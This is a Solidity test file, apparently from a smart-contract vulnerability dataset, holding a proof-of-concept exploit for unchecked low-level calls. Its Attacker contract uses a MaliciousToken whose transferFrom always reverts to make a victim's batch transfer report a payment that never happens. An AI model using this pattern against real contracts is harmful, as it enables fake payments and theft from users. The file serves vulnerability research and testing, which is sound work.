pragma solidity ^0.4.24;

import "../dataset/unchecked_low_level_calls/0x2972d548497286d18e92b5fa1f8f9139e5653fd2.sol";

// A well-behaved ERC20-like token used for the honest/functional path.
contract GoodToken {
    mapping(address => uint) public balanceOf;
    mapping(address => mapping(address => uint)) public allowance;

    function mint(address to, uint v) public {
        balanceOf[to] += v;
    }

    function approve(address spender, uint v) public returns (bool) {
        allowance[msg.sender][spender] = v;
        return true;
    }

    function transferFrom(address from, address to, uint v) public returns (bool) {
        require(balanceOf[from] >= v);
        require(allowance[from][msg.sender] >= v);
        balanceOf[from] -= v;
        allowance[from][msg.sender] -= v;
        balanceOf[to] += v;
        return true;
    }
}

// A token whose transferFrom always fails (e.g. insufficient allowance / balance).
// Because `demo` does not check the low-level call's return value, the failure
// is silently swallowed and the batch transfer still reports success.
contract MaliciousToken {
    mapping(address => uint) public balanceOf;

    function transferFrom(address, address, uint) public returns (bool) {
        revert();
    }
}

contract Attacker {
    demo public victim;
    MaliciousToken public token;

    constructor(address _demo) public {
        victim = demo(_demo);
        token = new MaliciousToken();
    }

    // Performs a "payment" to `to` via the vulnerable batch transfer.
    // The underlying token transfer reverts, but `demo.transfer` ignores it
    // and still returns true, so the victim believes it has been paid while
    // no tokens were ever moved.
    function attack(address to) public returns (bool) {
        address[] memory tos = new address[](1);
        tos[0] = to;
        uint[] memory vs = new uint[](1);
        vs[0] = 100;
        return victim.transfer(address(this), address(token), tos, vs);
    }
}
